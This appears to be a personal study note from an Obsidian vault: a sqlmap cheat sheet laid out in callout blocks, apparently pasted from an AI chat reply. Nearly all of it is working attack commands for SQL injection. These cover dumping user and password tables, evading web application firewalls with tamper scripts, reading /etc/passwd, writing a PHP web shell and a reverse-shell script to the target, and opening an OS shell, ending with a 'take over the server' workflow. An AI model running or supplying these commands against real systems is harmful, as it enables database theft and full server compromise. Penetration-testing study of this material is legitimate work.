# SQLMap=============Commands
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]

Here is the SQLMap Cheat Sheet remade exactly in the format you requested, perfectly optimized for your Obsidian vault.

***

# 🗺️ SQLMap Command Cheat Sheet

---

> [!info] 🧩 Basic Help & Execution
>
> ```bash
> sqlmap -h
> sqlmap -hh
> sqlmap -u "http://www.example.com/vuln.php?id=1" --batch
> ```
>
> **Example**
>
> ```bash
> sqlmap -u "http://10.10.10.10/login.php?user=admin" --batch
> ```

---

> [!tip] 🎯 Targeting & Request Configuration
>
> ```bash
> sqlmap 'http://www.example.com/' --data 'uid=1&name=test'
> sqlmap 'http://www.example.com/' --data 'uid=1*&name=test'
> sqlmap -r req.txt
> sqlmap ... --cookie='PHPSESSID=ab4530f4a7d10448457fa8b0eadac29c'
> sqlmap -u www.target.com --data='id=1' --method PUT
> ```
>
> **Example**
>
> ```bash
> sqlmap -u "http://10.10.10.10/api/v1/users" --data='{"id":1}' --method PUT --cookie="session=xyz"
> ```

---

> [!info] ⚙️ Troubleshooting & Attack Tuning
>
> ```bash
> sqlmap -u "http://www.target.com/vuln.php?id=1" --batch -t /tmp/traffic.txt
> sqlmap -u "http://www.target.com/vuln.php?id=1" -v 6 --batch
> sqlmap -u "www.example.com/?q=test" --prefix="%'))" --suffix="-- -"
> sqlmap -u www.example.com/?id=1 -v 3 --level=5
> ```
>
> **Example**
>
> ```bash
> sqlmap -u "http://10.10.10.10/search?q=test" --prefix="')" --suffix="-- -" -v 4
> ```

---

> [!tip] 🗄️ Database Enumeration
>
> ```bash
> sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba
> sqlmap -u "http://www.example.com/?id=1" --tables -D testdb
> sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb -C name,surname
> sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --where="name LIKE 'f%'"
> sqlmap -u "http://www.example.com/?id=1" --schema
> sqlmap -u "http://www.example.com/?id=1" --search -T user
> sqlmap -u "http://www.example.com/?id=1" --passwords --batch
> ```
>
> **Example**
>
> ```bash
> sqlmap -u "http://10.10.10.10/profile.php?id=1" --dump -T admins -D app_db -C username,password
> ```

---

> [!warning] 🛡️ Bypassing Web Application Protections
>
> ```bash
> sqlmap -u "http://www.example.com/" --data="id=1&csrf-token=WfF1sz..." --csrf-token="csrf-token"
> sqlmap --list-tampers
> ```
>
> **Example**
>
> ```bash
> sqlmap -u "http://10.10.10.10/search.php?id=1" --tamper=space2comment,randomcase,between --random-agent
> ```

---

> [!tip] 🔥 Post-Exploitation (File System & OS Access)
>
> ```bash
> sqlmap -u "http://www.example.com/?id=1" --is-dba
> sqlmap -u "http://www.example.com/?id=1" --file-read "/etc/passwd"
> sqlmap -u "http://www.example.com/?id=1" --file-write "shell.php" --file-dest "/var/www/html/shell.php"
> sqlmap -u "http://www.example.com/?id=1" --os-shell
> ```
>
> **Example**
>
> ```bash
> sqlmap -u "http://10.10.10.10/api.php?id=1" --file-write "/root/rev.sh" --file-dest "/tmp/rev.sh"
> ```

---

# 🧠 Mental Model

> [!quote] 🎯 Think Like This
>
> ```text
> Recon (Help/Batch) → Target (URL/Data/Request) → Tune (Prefix/Level/Verbose) → Enumerate (Schema/Dump) → Bypass (Tamper/CSRF) → Exploit (OS-Shell)
> ```
>
> Typical flow:
>
> ```bash
> sqlmap -u "URL" --batch  # Initial check
> sqlmap -u "URL" --tables -D dbname  # Find juicy tables
> sqlmap -u "URL" --dump -T users -C password --tamper=space2comment  # Extract & bypass WAF
> sqlmap -u "URL" --os-shell  # Take over the server
> ```

---

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[🗂️ UTILS_HUB]]
